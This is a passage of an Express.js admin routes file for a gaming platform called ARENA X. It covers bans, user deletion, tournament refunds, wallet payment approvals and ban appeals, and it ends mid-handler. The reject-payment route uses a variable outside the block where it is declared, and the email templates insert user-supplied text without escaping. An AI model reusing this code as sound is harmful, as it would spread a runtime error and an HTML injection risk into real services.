const express = require('express');
const router = express.Router();
const mongoose = require('mongoose');
const { protect, authorize } = require('../middleware/auth');
const { Report, PaymentRequest, WalletTransaction, AdminAuditLog } = require('../models/index');
const Clan = require('../models/Clan');
const User = require('../models/User');

// Helper to log admin actions
async function logAdminAction(adminId, action, targetType, targetId, details, session = null) {
  try {
    const logDoc = {
      admin: adminId,
      action,
      targetType,
      targetId: String(targetId),
      details: details || '',
    };
    if (session) {
      await AdminAuditLog.create([logDoc], { session });
    } else {
      await AdminAuditLog.create(logDoc);
    }
  } catch (err) {
    console.error('Failed to log admin action:', err);
  }
}


// Middleware to restrict access to Admins and Sub Admins
const adminOnly = [protect, authorize('owner', 'admin', 'sub_admin', 'sub-admin')];
const ownerOnly = [protect, authorize('owner')];

// @desc    Get platform statistics
// @route   GET /api/admin/stats
// @access  Private/Admin
router.get('/stats', adminOnly, async (req, res, next) => {
  try {
    const userCount = await User.countDocuments();
    const clanCount = await Clan.countDocuments();
    const pendingDisputes = await Report.countDocuments({ status: 'pending' });
    const pendingPayments = await PaymentRequest.countDocuments({ status: { $in: ['pending', 'in_review'] } });

    res.json({
      success: true,
      data: {
        activeUsers: userCount,
        pendingDisputes,
        registeredClans: clanCount,
        pendingPayments,
        database: 'Connected (Atlas)'
      }
    });
  } catch (err) {
    next(err);
  }
});

// @desc    Get administrative audit logs
// @route   GET /api/admin/audit-logs
// @access  Private/Admin
router.get('/audit-logs', adminOnly, async (req, res, next) => {
  try {
    const logs = await AdminAuditLog.find()
      .populate('admin', 'name username')
      .sort({ createdAt: -1 })
      .limit(100);
    res.json({ success: true, data: logs });
  } catch (err) {
    next(err);
  }
});

// @desc    Get all reports (disputes)
// @route   GET /api/admin/reports
// @access  Private/Admin
router.get('/reports', adminOnly, async (req, res, next) => {
  try {
    const reports = await Report.find()
      .populate('reporter', 'name tag')
      .populate('reported', 'name tag')
      .sort('-createdAt');

    res.json({
      success: true,
      data: reports
    });
  } catch (err) {
    next(err);
  }
});

// @desc    Resolve or dismiss a dispute report
// @route   POST /api/admin/reports/:id/resolve
// @access  Private/Admin
router.post('/reports/:id/resolve', adminOnly, async (req, res, next) => {
  try {
    const { action, resolution } = req.body; // action: 'resolve' or 'dismiss'
    const report = await Report.findById(req.params.id);

    if (!report) return res.status(404).json({ success: false, message: 'Report not found' });

    report.status = action === 'resolve' ? 'resolved' : 'dismissed';
    report.resolvedBy = req.user._id;
    report.resolution = resolution || 'Resolved by administrator';
    await report.save();

    // If resolved for cheating, ban the user!
    if (action === 'resolve' && report.reported) {
      await User.findByIdAndUpdate(report.reported, { banned: true });
    }

    await logAdminAction(req.user._id, action === 'resolve' ? 'RESOLVE_REPORT' : 'DISMISS_REPORT', 'Report', report._id, `Resolution: ${report.resolution}`);

    res.json({
      success: true,
      data: report
    });
  } catch (err) {
    next(err);
  }
});

// @desc    Get pending tournaments
// @route   GET /api/admin/tournaments/pending
// @access  Private/Admin
router.get('/tournaments/pending', adminOnly, async (req, res, next) => {
  try {
    const Tournament = require('../models/Tournament');
    const pending = await Tournament.find({ status: 'pending' })
      .populate('host', 'name username');

    res.json({ success: true, data: pending });
  } catch (err) {
    next(err);
  }
});

// @desc    Approve or reject a pending tournament
// @route   PATCH /api/admin/tournaments/:id/:action(approve|reject)
// @access  Private/Admin
router.patch('/tournaments/:id/:action', adminOnly, async (req, res, next) => {
  try {
    const Tournament = require('../models/Tournament');
    const { action } = req.params;
    const t = await Tournament.findById(req.params.id);
    if (!t) return res.status(404).json({ success: false, message: 'Tournament not found' });

    if (action === 'approve') {
      t.status = 'open';
    } else if (action === 'reject') {
      t.status = 'cancelled';
    } else {
      return res.status(400).json({ success: false, message: 'Invalid action' });
    }

    await t.save();
    res.json({ success: true, data: t });
  } catch (err) {
    next(err);
  }
});

// @desc    Get pending clan verifications
// @route   GET /api/admin/clans/pending
// @access  Private/Admin
router.get('/clans/pending', adminOnly, async (req, res, next) => {
  try {
    const clans = await Clan.find({ status: 'pending' })
      .populate('leader', 'name tag');

    res.json({
      success: true,
      data: clans
    });
  } catch (err) {
    next(err);
  }
});

// @desc    Verify clan registration (approve/reject)
// @route   POST /api/admin/clans/:id/verify
// @access  Private/Admin
router.post('/clans/:id/verify', adminOnly, async (req, res, next) => {
  try {
    const { action } = req.body; // action: 'approve' or 'reject'
    const clan = await Clan.findById(req.params.id);

    if (!clan) return res.status(404).json({ success: false, message: 'Clan not found' });

    clan.status = action === 'approve' ? 'approved' : 'rejected';
    if (action === 'approve') {
      clan.verified = true;
      clan.verifiedAt = new Date();
      await User.findByIdAndUpdate(clan.leader, { role: 'clan_leader', clan: clan._id });
    } else {
      clan.verified = false;
      await User.findByIdAndUpdate(clan.leader, { role: 'player', clan: null });
    }
    await clan.save();

    await logAdminAction(req.user._id, action === 'approve' ? 'VERIFY_CLAN_APPROVE' : 'VERIFY_CLAN_REJECT', 'Clan', clan._id, `Action: ${action}`);

    res.json({
      success: true,
      data: clan
    });
  } catch (err) {
    next(err);
  }
});

// @desc    Ban or Unban a user
// @route   POST /api/admin/users/:id/ban
// @access  Private/Admin
router.post('/users/:id/ban', adminOnly, async (req, res, next) => {
  try {
    const { banned, reason } = req.body;
    const user = await User.findById(req.params.id);
    if (!user) return res.status(404).json({ success: false, message: 'User not found' });

    if (user.role === 'owner' && req.user.role !== 'owner') {
      return res.status(403).json({ success: false, message: 'You cannot ban an owner' });
    }
    if (user.role === 'admin' && req.user.role !== 'owner') {
      return res.status(403).json({ success: false, message: 'You cannot ban a fellow admin' });
    }

    user.banned = banned;
    if (banned) {
      user.bannedReason = reason || 'Banned by administrator';

      // Cascade: remove from clan if member (not leader — leader clans stay intact)
      if (user.clan) {
        await Clan.updateMany({ members: user._id }, { $pull: { members: user._id, viceLeaders: user._id } });
        user.clan = null;
        if (user.role === 'clan_leader') user.role = 'player';
      }

      // Cascade: remove from other users' followers/following lists
      await User.updateMany(
        { $or: [{ followers: user._id }, { following: user._id }] },
        { $pull: { followers: user._id, following: user._id } }
      );

      // Force logout via Pusher
      const pusher = require('../utils/pusher');
      await pusher.trigger(`private-user-${user._id}`, 'force-logout', {
        reason: `Banned: ${user.bannedReason}`
      });
    } else {
      user.bannedReason = undefined;
    }
    await user.save();

    await logAdminAction(req.user._id, banned ? 'BAN_USER' : 'UNBAN_USER', 'User', user._id, `Reason: ${reason || 'No reason provided'}`);

    res.json({ success: true, message: `User has been ${banned ? 'banned' : 'unbanned'}`, data: user });
  } catch (err) {
    next(err);
  }
});

// @desc    Revoke all active sessions/refresh tokens for a user
// @route   POST /api/admin/users/:id/revoke-sessions
// @access  Private/Admin
router.post('/users/:id/revoke-sessions', adminOnly, async (req, res, next) => {
  try {
    const userId = req.params.id;
    const user = await User.findById(userId);
    if (!user) return res.status(404).json({ success: false, message: 'User not found' });

    const { RefreshToken } = require('../models/index');
    await RefreshToken.updateMany({ user: userId.toString() }, { isRevoked: true });

    try {
      const db = require('../utils/db');
      await db.query('DELETE FROM refresh_tokens WHERE "userId" = $1', [userId.toString()]);
    } catch (pgErr) {
      console.warn("PostgreSQL refresh token deletion failed:", pgErr.message);
    }

    const pusher = require('../utils/pusher');
    await pusher.trigger(`private-user-${userId}`, 'force-logout', {
      reason: 'Your sessions have been revoked by an administrator.'
    });

    await logAdminAction(req.user._id, 'REVOKE_SESSIONS', 'User', userId, 'Revoked all active sessions');

    res.json({ success: true, message: 'Sessions successfully revoked' });
  } catch (err) {
    next(err);
  }
});

// @desc    Delete a user and cascade delete all their related data
// @route   DELETE /api/admin/users/:id
// @access  Private/Admin
router.delete('/users/:id', adminOnly, async (req, res, next) => {
  try {
    const userId = req.params.id;
    const user = await User.findById(userId);
    if (!user) return res.status(404).json({ success: false, message: 'User not found' });

    const Tournament = require('../models/Tournament');
    const { Message, ChatViolation, BanAppeal } = require('../models/index');
    const Notification = require('../models/Notification');
    const { CommunityPost } = require('../models/Community');
    const db = require('../utils/db');

    // 1. Clan Disband/Cleanup
    const leaderClan = await Clan.findOne({ leader: userId });
    if (leaderClan) {
      await User.updateMany({ clan: leaderClan._id }, { clan: null, role: 'player' });
      await Clan.findByIdAndDelete(leaderClan._id);
    }
    await Clan.updateMany({ members: userId }, { $pull: { members: userId } });

    // 2. Tournament Cleanup
    const tournaments = await Tournament.find({ 'teams.players': userId });
    for (const t of tournaments) {
      t.teams = t.teams.map(team => {
        team.players = team.players.filter(p => p.toString() !== userId);
        return team;
      }).filter(team => team.players.length > 0);
      await t.save();
    }

    // 3. Delete messages
    await Message.deleteMany({ $or: [{ sender: userId }, { recipient: userId }] });

    // 4. Delete notifications
    await Notification.deleteMany({ user: userId });

    // 5. Delete wallet transactions
    await WalletTransaction.deleteMany({ user: userId });

    // 6. Delete chat violations
    await ChatViolation.deleteMany({ user: userId });

    // 7. Delete community posts and reactions
    await CommunityPost.deleteMany({ author: userId });
    await CommunityPost.updateMany(
      { $or: [{ winVotes: userId }, { lossVotes: userId }] },
      { $pull: { winVotes: userId, lossVotes: userId } }
    );

    // 8. Delete appeals
    await BanAppeal.deleteMany({ user: userId });

    // 9. Delete recruitment posts
    const { RecruitmentPost } = require('../models/index');
    await RecruitmentPost.deleteMany({ user: userId });

    // 10. Delete reports filed by or about the user
    await Report.deleteMany({ $or: [{ reporter: userId }, { reported: userId }] });

    // 11. Delete payment requests
    await PaymentRequest.deleteMany({ user: userId });

    // 9. Delete user from MongoDB
    await User.findByIdAndDelete(userId);

    // 10. Delete user from PostgreSQL
    try {
      await db.query('DELETE FROM users WHERE id = $1', [userId]);
      await db.query('DELETE FROM chat_violations WHERE "userId" = $1', [userId]);
      await db.query('DELETE FROM refresh_tokens WHERE "userId" = $1', [userId]);
      await db.query('DELETE FROM ban_appeals WHERE user_id = $1', [userId]);
    } catch (pgErr) {
      console.warn("PostgreSQL delete cascade failed/bypassed:", pgErr.message);
    }

    await logAdminAction(req.user._id, 'DELETE_USER', 'User', userId, `Deleted user username: ${user.username}`);

    res.json({ success: true, message: 'User and all related data deleted successfully' });
  } catch (err) {
    next(err);
  }
});

// @desc    Delete/Disband a clan
// @route   DELETE /api/admin/clans/:id
// @access  Private/Admin
router.delete('/clans/:id', adminOnly, async (req, res, next) => {
  try {
    const clan = await Clan.findById(req.params.id);
    if (!clan) return res.status(404).json({ success: false, message: 'Clan not found' });

    // Clear clan reference for all members
    await User.updateMany({ clan: clan._id }, { clan: null, role: 'player' });

    await Clan.findByIdAndDelete(clan._id);

    await logAdminAction(req.user._id, 'DELETE_CLAN', 'Clan', clan._id, `Deleted clan name: ${clan.name}`);

    res.json({ success: true, message: 'Clan deleted successfully' });
  } catch (err) {
    next(err);
  }
});

// @desc    Delete a tournament (with refunds if applicable)
// @route   DELETE /api/admin/tournaments/:id
// @access  Private/Admin
router.delete('/tournaments/:id', adminOnly, async (req, res, next) => {
  let session = null;
  try {
    try {
      session = await mongoose.startSession();
      session.startTransaction();
    } catch (sessionErr) {
      session = null;
    }

    const Tournament = require('../models/Tournament');
    const tournament = session
      ? await Tournament.findById(req.params.id).session(session)
      : await Tournament.findById(req.params.id);

    if (!tournament) {
      if (session) {
        await session.abortTransaction();
        session.endSession();
      }
      return res.status(404).json({ success: false, message: 'Tournament not found' });
    }

    // Refund entry fee if paid
    if (tournament.entryFee > 0 && tournament.teams && tournament.teams.length > 0) {
      for (const team of tournament.teams) {
        if (team.paid) {
          for (const playerId of team.players) {
            const player = session
              ? await User.findById(playerId).session(session)
              : await User.findById(playerId);

            if (player) {
              player.walletBalance += Number(tournament.entryFee);
              if (session) {
                await player.save({ session });
                await WalletTransaction.create([{
                  user: player._id,
                  type: 'credit',
                  amount: Number(tournament.entryFee),
                  description: `Refund: Tournament Deleted — ${tournament.title}`,
                  reference: tournament._id.toString(),
                }], { session });
              } else {
                await player.save();
                await WalletTransaction.create({
                  user: player._id,
                  type: 'credit',
                  amount: Number(tournament.entryFee),
                  description: `Refund: Tournament Deleted — ${tournament.title}`,
                  reference: tournament._id.toString(),
                });
              }
            }
          }
        }
      }
    }

    if (session) {
      await Tournament.findByIdAndDelete(tournament._id).session(session);
      await logAdminAction(req.user._id, 'DELETE_TOURNAMENT', 'Tournament', tournament._id, `Deleted tournament: ${tournament.title}, entry fee: ${tournament.entryFee}`, session);
      await session.commitTransaction();
      session.endSession();
    } else {
      await Tournament.findByIdAndDelete(tournament._id);
      await logAdminAction(req.user._id, 'DELETE_TOURNAMENT', 'Tournament', tournament._id, `Deleted tournament: ${tournament.title}, entry fee: ${tournament.entryFee}`);
    }

    res.json({ success: true, message: 'Tournament deleted and entries refunded' });
  } catch (err) {
    if (session) {
      await session.abortTransaction();
      session.endSession();
    }
    next(err);
  }
});

// ============================================================
// PAYMENT MANAGEMENT
// ============================================================

// @desc    Get all payment requests
// @route   GET /api/admin/payments
// @access  Private/Admin
router.get('/payments', adminOnly, async (req, res, next) => {
  try {
    const { status } = req.query;
    const query = {};
    if (status) query.status = status;
    const payments = await PaymentRequest.find(query)
      .populate('user', 'name username tag avatar walletBalance')
      .populate('reviewedBy', 'name username')
      .sort({ createdAt: -1 })
      .limit(100);
    res.json({ success: true, data: payments });
  } catch (err) {
    next(err);
  }
});

// @desc    Approve a payment request
// @route   POST /api/admin/payments/:id/approve
// @access  Private/Admin
router.post('/payments/:id/approve', ownerOnly, async (req, res, next) => {
  let session = null;
  try {
    try {
      session = await mongoose.startSession();
      session.startTransaction();
    } catch (sessionErr) {
      session = null;
    }

    const payment = session
      ? await PaymentRequest.findById(req.params.id).session(session)
      : await PaymentRequest.findById(req.params.id);

    if (!payment) {
      if (session) {
        await session.abortTransaction();
        session.endSession();
      }
      return res.status(404).json({ success: false, message: 'Payment not found' });
    }
    if (payment.status === 'approved') {
      if (session) {
        await session.abortTransaction();
        session.endSession();
      }
      return res.status(400).json({ success: false, message: 'Already approved' });
    }

    payment.status = 'approved';
    payment.reviewedBy = req.user._id;
    payment.reviewedAt = new Date();
    payment.adminNote = req.body.note || '';

    // Handle optional screenshot proof via ImageKit
    const { uploadBase64ToImageKit } = require('../utils/imagekit');
    let adminScreenshotUrl = '';
    if (req.body.screenshot && req.body.screenshot.startsWith('data:image')) {
      try {
        const uploadRes = await uploadBase64ToImageKit(req.body.screenshot, `admin_payment_${payment._id}_${Date.now()}.png`, "/payments");
        adminScreenshotUrl = uploadRes;
        payment.screenshot = adminScreenshotUrl; // Admin proof stored
      } catch (err) {
        console.error("ImageKit admin payment upload failed:", err);
      }
    }


    const user = session
      ? await User.findById(payment.user).session(session)
      : await User.findById(payment.user);

    if (!user) {
      if (session) {
        await session.abortTransaction();
        session.endSession();
      }
      return res.status(404).json({ success: false, message: 'User not found' });
    }

    if (session) {
      await payment.save({ session });
    } else {
      await payment.save();
    }

    if (payment.type === 'deposit') {
      // Credit the amount to user wallet
      user.walletBalance += payment.amount;
      if (session) {
        await user.save({ session });
        await WalletTransaction.create([{
          user: user._id,
          type: 'credit',
          amount: payment.amount,
          description: `Deposit approved — UPI Payment`,
          reference: payment._id.toString(),
          status: 'completed',
        }], { session });
      } else {
        await user.save();
        await WalletTransaction.create({
          user: user._id,
          type: 'credit',
          amount: payment.amount,
          description: `Deposit approved — UPI Payment`,
          reference: payment._id.toString(),
          status: 'completed',
        });
      }
    } else if (payment.type === 'withdraw') {
      // Amount already deducted when request was made, just record the transaction
      if (session) {
        await WalletTransaction.create([{
          user: user._id,
          type: 'debit',
          amount: payment.amount,
          description: `Withdrawal processed — Bank Transfer`,
          reference: payment._id.toString(),
          status: 'completed',
        }], { session });
      } else {
        await WalletTransaction.create({
          user: user._id,
          type: 'debit',
          amount: payment.amount,
          description: `Withdrawal processed — Bank Transfer`,
          reference: payment._id.toString(),
          status: 'completed',
        });
      }
    }

    if (payment.type === 'withdraw' && user.email) {
      const { sendResendEmail } = require('../utils/resend');
      const html = `
        <div style="font-family: Arial, sans-serif; max-width: 600px; margin: 0 auto; background-color: #0c0d10; color: #fff; padding: 20px; border-radius: 10px;">
          <h2 style="color: #00eefc;">ARENA X - Withdrawal Processed</h2>
          <p>Hello <strong>${user.name}</strong>,</p>
          <p>Your withdrawal request for <strong>₹${payment.amount}</strong> has been successfully processed by our team.</p>
          <div style="background-color: #1a1c23; padding: 15px; border-radius: 8px; margin: 20px 0; border: 1px solid #bc13fe;">
            <p style="margin: 5px 0;"><strong>Transaction ID:</strong> ${payment._id}</p>
            <p style="margin: 5px 0;"><strong>Amount:</strong> ₹${payment.amount}</p>
            <p style="margin: 5px 0;"><strong>Date:</strong> ${new Date().toLocaleString()}</p>
          </div>
          ${payment.adminNote ? `<p style="color: #a78bfa;"><strong>Message from Team:</strong> ${payment.adminNote}</p>` : ''}
          ${adminScreenshotUrl ? `
            <div style="margin: 20px 0; text-align: center;">
              <p style="color: #fbbf24; font-size: 0.85em; text-transform: uppercase; letter-spacing: 1px;">Official Payment Receipt Attached</p>
              <img src="${adminScreenshotUrl}" alt="Payout Receipt" style="max-width: 100%; height: auto; border: 3px solid rgba(188,19,254,0.3); border-radius: 8px; margin-top: 10px;" />
            </div>
          ` : ''}
          <p>The funds should reflect in your bank account shortly.</p>
          <p>Keep gaming,<br/>The ARENA X Team</p>
        </div>
      `;
      sendResendEmail({ to: user.email, subject: 'ARENA X - Withdrawal Invoice', html }).catch(console.error);
    }

    if (session) {
      await logAdminAction(req.user._id, 'APPROVE_PAYMENT', 'PaymentRequest', payment._id, `Type: ${payment.type}, Amount: ${payment.amount}`, session);
      await session.commitTransaction();
      session.endSession();
    } else {
      await logAdminAction(req.user._id, 'APPROVE_PAYMENT', 'PaymentRequest', payment._id, `Type: ${payment.type}, Amount: ${payment.amount}`);
    }

    res.json({ success: true, message: `Payment ${payment.type} approved`, data: payment });
  } catch (err) {
    if (session) {
      await session.abortTransaction();
      session.endSession();
    }
    next(err);
  }
});

// @desc    Reject a payment request
// @route   POST /api/admin/payments/:id/reject
// @access  Private/Admin
router.post('/payments/:id/reject', ownerOnly, async (req, res, next) => {
  let session = null;
  try {
    try {
      session = await mongoose.startSession();
      session.startTransaction();
    } catch (sessionErr) {
      session = null;
    }

    const payment = session
      ? await PaymentRequest.findById(req.params.id).session(session)
      : await PaymentRequest.findById(req.params.id);

    if (!payment) {
      if (session) {
        await session.abortTransaction();
        session.endSession();
      }
      return res.status(404).json({ success: false, message: 'Payment not found' });
    }
    if (payment.status === 'approved') {
      if (session) {
        await session.abortTransaction();
        session.endSession();
      }
      return res.status(400).json({ success: false, message: 'Cannot reject an approved payment' });
    }

    payment.status = 'rejected';
    payment.reviewedBy = req.user._id;
    payment.reviewedAt = new Date();
    payment.adminNote = req.body.note || 'Rejected by admin';

    if (session) {
      await payment.save({ session });
    } else {
      await payment.save();
    }

    // If it was a withdrawal, refund the held amount
    if (payment.type === 'withdraw') {
      const user = session
        ? await User.findById(payment.user).session(session)
        : await User.findById(payment.user);

      if (user) {
        user.walletBalance += payment.amount;
        if (session) {
          await user.save({ session });
        } else {
          await user.save();
        }
      }
    }

    if (payment.type === 'withdraw' && user && user.email) {
      const { sendResendEmail } = require('../utils/resend');
      const html = `
        <div style="font-family: Arial, sans-serif; max-width: 600px; margin: 0 auto; background-color: #0c0d10; color: #fff; padding: 20px; border-radius: 10px;">
          <h2 style="color: #ef4444;">ARENA X - Withdrawal Rejected</h2>
          <p>Hello <strong>${user.name}</strong>,</p>
          <p>Unfortunately, your recent withdrawal request for <strong>₹${payment.amount}</strong> was rejected by our administrative team.</p>
          <div style="background-color: #1a1c23; padding: 15px; border-radius: 8px; margin: 20px 0; border: 1px solid #ef4444;">
            <p style="margin: 5px 0; color: #f87171;"><strong>Reason:</strong> ${payment.adminNote || 'No reason provided'}</p>
          </div>
          <p>The amount of ₹${payment.amount} has been refunded to your Arena X Wallet balance.</p>
          <p>If you believe this was an error, please contact support.</p>
          <p>Keep gaming,<br/>The ARENA X Team</p>
        </div>
      `;
      sendResendEmail({ to: user.email, subject: 'ARENA X - Withdrawal Rejected', html }).catch(console.error);
    }

    if (session) {
      await logAdminAction(req.user._id, 'REJECT_PAYMENT', 'PaymentRequest', payment._id, `Type: ${payment.type}, Amount: ${payment.amount}, Note: ${payment.adminNote}`, session);
      await session.commitTransaction();
      session.endSession();
    } else {
      await logAdminAction(req.user._id, 'REJECT_PAYMENT', 'PaymentRequest', payment._id, `Type: ${payment.type}, Amount: ${payment.amount}, Note: ${payment.adminNote}`);
    }

    res.json({ success: true, message: `Payment ${payment.type} rejected`, data: payment });
  } catch (err) {
    if (session) {
      await session.abortTransaction();
      session.endSession();
    }
    next(err);
  }
});

// @desc    Admin sends money directly to a user's wallet
// @route   POST /api/admin/payments/send-money
// @access  Private/Admin
router.post('/payments/send-money', ownerOnly, async (req, res, next) => {
  let session = null;
  try {
    const { userId, amount, description, twoFactorCode } = req.body;
    const parsedAmount = Number(amount);
    if (!userId || isNaN(parsedAmount) || parsedAmount <= 0) {
      return res.status(400).json({ success: false, message: 'Valid user ID and amount required' });
    }

    if (parsedAmount >= 5000) {
      if (!twoFactorCode) {
        const crypto = require('crypto');
        const otpCode = crypto.randomInt(100000, 1000000).toString();
        req.user.twoFactorCode = otpCode;
        req.user.twoFactorExpire = Date.now() + 5 * 60 * 1000;
        await req.user.save();

        const { sendEmail } = require('../utils/sendEmail');
        if (req.user.email) {
          sendEmail(req.user.email, 'Admin Action: Transfer OTP', `Your OTP to send ₹${parsedAmount} to user ${userId} is ${otpCode}. It expires in 5 minutes.`);
        }

        return res.json({ success: false, require2FA: true, message: 'Verification code sent to your email for this high-value transfer.' });
      } else {
        if (req.user.twoFactorCode !== twoFactorCode || req.user.twoFactorExpire < Date.now()) {
          return res.status(400).json({ success: false, message: 'Invalid or expired OTP code' });
        }
        req.user.twoFactorCode = undefined;
        req.user.twoFactorExpire = undefined;
        await req.user.save();
      }
    }

    try {
      session = await mongoose.startSession();
      session.startTransaction();
    } catch (sessionErr) {
      session = null;
    }

    const user = session
      ? await User.findById(userId).session(session)
      : await User.findById(userId);

    if (!user) {
      if (session) {
        await session.abortTransaction();
        session.endSession();
      }
      return res.status(404).json({ success: false, message: 'User not found' });
    }

    user.walletBalance += parsedAmount;

    if (session) {
      await user.save({ session });
      await WalletTransaction.create([{
        user: user._id,
        type: 'credit',
        amount: parsedAmount,
        description: description || 'Admin credit — Prize/Reward',
        status: 'completed',
      }], { session });
      await logAdminAction(req.user._id, 'SEND_MONEY', 'User', user._id, `Amount: ${parsedAmount}, Description: ${description || 'Admin credit — Prize/Reward'}`, session);
      await session.commitTransaction();
      session.endSession();
    } else {
      await user.save();
      await WalletTransaction.create({
        user: user._id,
        type: 'credit',
        amount: parsedAmount,
        description: description || 'Admin credit — Prize/Reward',
        status: 'completed',
      });
      await logAdminAction(req.user._id, 'SEND_MONEY', 'User', user._id, `Amount: ${parsedAmount}, Description: ${description || 'Admin credit — Prize/Reward'}`);
    }

    res.json({ success: true, message: `₹${parsedAmount} sent to ${user.name}`, balance: user.walletBalance });
  } catch (err) {
    if (session) {
      await session.abortTransaction();
      session.endSession();
    }
    next(err);
  }
});

// @desc    Get all chat safety violations
// @route   GET /api/admin/violations
// @access  Private/Admin
router.get('/violations', adminOnly, async (req, res, next) => {
  try {
    const { ChatViolation } = require('../models/index');
    const violations = await ChatViolation.find()
      .populate('user', 'name username tag avatar role banned bannedReason')
      .sort({ createdAt: -1 });

    res.json({ success: true, data: violations });
  } catch (err) {
    next(err);
  }
});

// @desc    Clear all chat safety violations and warning strikes across the entire platform
// @route   POST /api/admin/violations/clear-all
// @access  Private/Admin
router.post('/violations/clear-all', adminOnly, async (req, res, next) => {
  try {
    const { ChatViolation } = require('../models/index');
    await ChatViolation.deleteMany({});
    await User.updateMany({}, { $set: { warnings: 0, 'conductRecord.warnings': 0 } });

    try {
      const db = require('../utils/db');
      await db.query('DELETE FROM chat_violations');
      await db.query('UPDATE users SET warnings = 0');
    } catch (pgErr) {
      console.warn("PostgreSQL clear violations failed:", pgErr.message);
    }

    await logAdminAction(req.user._id, 'CLEAR_ALL_STRIKES', 'Platform', req.user._id, 'Cleared all platform safety strikes and violations');
    res.json({ success: true, message: 'All warning strikes and safety violations have been cleared platform-wide.' });
  } catch (err) {
    next(err);
  }
});

// @desc    Clear strikes for a specific user
// @route   POST /api/admin/users/:id/clear-strikes
// @access  Private/Admin
router.post('/users/:id/clear-strikes', adminOnly, async (req, res, next) => {
  try {
    const user = await User.findById(req.params.id);
    if (!user) return res.status(404).json({ success: false, message: 'User not found' });

    user.warnings = 0;
    user.conductRecord = { warnings: 0 };
    await user.save();

    const { ChatViolation } = require('../models/index');
    await ChatViolation.deleteMany({ user: user._id });

    try {
      const db = require('../utils/db');
      await db.query('DELETE FROM chat_violations WHERE "userId" = $1', [user._id.toString()]);
      await db.query('UPDATE users SET warnings = 0 WHERE id = $1', [user._id.toString()]);
    } catch (pgErr) {
      console.warn("PostgreSQL clear user strikes failed:", pgErr.message);
    }

    await logAdminAction(req.user._id, 'CLEAR_USER_STRIKES', 'User', user._id, `Cleared all strikes for user ${user.username}`);
    res.json({ success: true, message: `All warning strikes cleared for ${user.name}`, data: user });
  } catch (err) {
    next(err);
  }
});

// @desc    Get all users for admin console list
// @route   GET /api/admin/users
// @access  Private/Admin
router.get('/users', adminOnly, async (req, res, next) => {
  try {
    const users = await User.find().select('-password').sort({ createdAt: -1 });
    res.json({ success: true, data: users });
  } catch (err) {
    next(err);
  }
});

// @desc    Get all community posts
// @route   GET /api/admin/posts
// @access  Private/Admin
router.get('/posts', adminOnly, async (req, res, next) => {
  try {
    const { CommunityPost } = require('../models/Community');
    const posts = await CommunityPost.find()
      .populate('author', 'name username tag avatar')
      .populate('community', 'name')
      .sort('-createdAt')
      .limit(100);
    res.json({ success: true, data: posts });
  } catch (err) {
    next(err);
  }
});

// @desc    Delete a community post
// @route   DELETE /api/admin/posts/:postId
// @access  Private/Admin
router.delete('/posts/:postId', adminOnly, async (req, res, next) => {
  try {
    const { CommunityPost } = require('../models/Community');
    const post = await CommunityPost.findById(req.params.postId);
    if (!post) return res.status(404).json({ success: false, message: 'Community post not found' });

    await CommunityPost.findByIdAndDelete(req.params.postId);

    await logAdminAction(req.user._id, 'DELETE_POST', 'CommunityPost', post._id, `Deleted post by author: ${post.author}`);

    res.json({ success: true, message: 'Community post deleted successfully' });
  } catch (err) {
    next(err);
  }
});

// @desc    Get all ban appeals
// @route   GET /api/admin/appeals
// @access  Private/Admin
router.get('/appeals', adminOnly, async (req, res, next) => {
  try {
    const { BanAppeal } = require('../models/index');
    const { status } = req.query; // e.g. PENDING, APPROVED, REJECTED
    const query = status ? { status } : {};

    const appeals = await BanAppeal.find(query)
      .populate('user', 'name username email phone bannedReason')
      .sort('-createdAt');

    res.json({
      success: true,
      data: appeals
    });
  } catch (err) {
    next(err);
  }
});

// @desc    Resolve a ban appeal (Approve / Reject)
// @route   PATCH /api/admin/appeals/:id
// @access  Private/Admin
router.patch('/appeals/:id', adminOnly, async (req, res, next) => {
  try {
    const { action, notes } = req.body; // action: 'APPROVE' or 'REJECT'
    if (action !== 'APPROVE' && action !== 'REJECT') {
      return res.status(400).json({ success: false, message: 'Action must be APPROVE or REJECT' });
    }

    const { BanAppeal, ChatViolation } = require('../models/index');
    const appeal = await BanAppeal.findById(req.params.id);
    if (!appeal) {
      return res.status(404).json({ success: false, message: 'Ban appeal not found' });
    }

    if (appeal.status !== 'PENDING') {
      return res.status(400).json({ success: false, message: 'This appeal has already been resolved' });
    }

    // Update appeal status
    appeal.status = action === 'APPROVE' ? 'APPROVED' : 'REJECTED';
    appeal.adminNotes = notes || '';
    appeal.reviewedBy = req.user._id;
    await appeal.save();

    const db = require('../utils/db');

    if (action === 'APPROVE') {
      // 1. Reinstate user in MongoDB
      const User = require('../models/User');
      const user = await User.findById(appeal.user);
      if (user) {
        user.banned = false;
        user.bannedReason = '';
        user.conductRecord = { warnings: 0 };
        await user.save();
      }

      // 2. Clear violations in MongoDB
      await ChatViolation.deleteMany({ user: appeal.user });

      // 3. Reinstate user in PostgreSQL
      try {
        await db.query(
          'UPDATE users SET banned = false, "bannedReason" = NULL, warnings = 0 WHERE id = $1',
          [appeal.user.toString()]
        );
        // Clear violations in PostgreSQL
        await db.query('DELETE FROM chat_violations WHERE "userId" = $1', [appeal.user.toString()]);
      } catch (pgErr) {
        console.warn("PostgreSQL user reinstatement failed:", pgErr.message);
      }
    }

    // Try updating PostgreSQL appeal status
    try {
      const pgAppealStatus = action === 'APPROVE' ? 'APPROVED' : 'REJECTED';
      await db.query(
        'UPDATE ban_appeals SET status = $2::"BanAppealStatus", admin_notes = $3, reviewed_by = $4, updated_at = NOW() WHERE id = $1',
        [appeal.id || req.params.id, pgAppealStatus, notes || '', req.user._id.toString()]
      );
    } catch (pgErr) {
      console.warn("PostgreSQL ban appeal status update failed:", pgErr.message);
    }

    // Create system notification
    const Notification = require('../models/Notification');
    await Notification.create({
      user: appeal.user,
      type: 'system',
      title: action === 'APPROVE' ? 'Ban Appeal Approved' : 'Ban Appeal Rejected',
      message: action === 'APPROVE'
        ? 'Congratulations! Your appeal was approved and your account has been reinstated.'
        : `Your appeal has been rejected. Admin notes: ${notes || 'No details provided.'}`,
    });

    await logAdminAction(req.user._id, 'RESOLVE_APPEAL', 'BanAppeal', appeal._id, `Action: ${action}, Status: ${appeal.status}, Notes: ${notes || ''}`);

    res.json({
      success: true,
      message: `Appeal successfully ${action === 'APPROVE' ? 'approved and user reinstated' : 'rejected'}.`,
      appeal
    });
  } catch (err) {
    next(err);
  }
});

// @desc    Change user role
// @route   PATCH /api/admin/users/:id/role
// @access  Private/Owner
router.patch('/users/:id/role', ownerOnly, async (req, res, next) => {
  try {
    const { role } = req.body;
    const user = await User.findById(req.params.id);
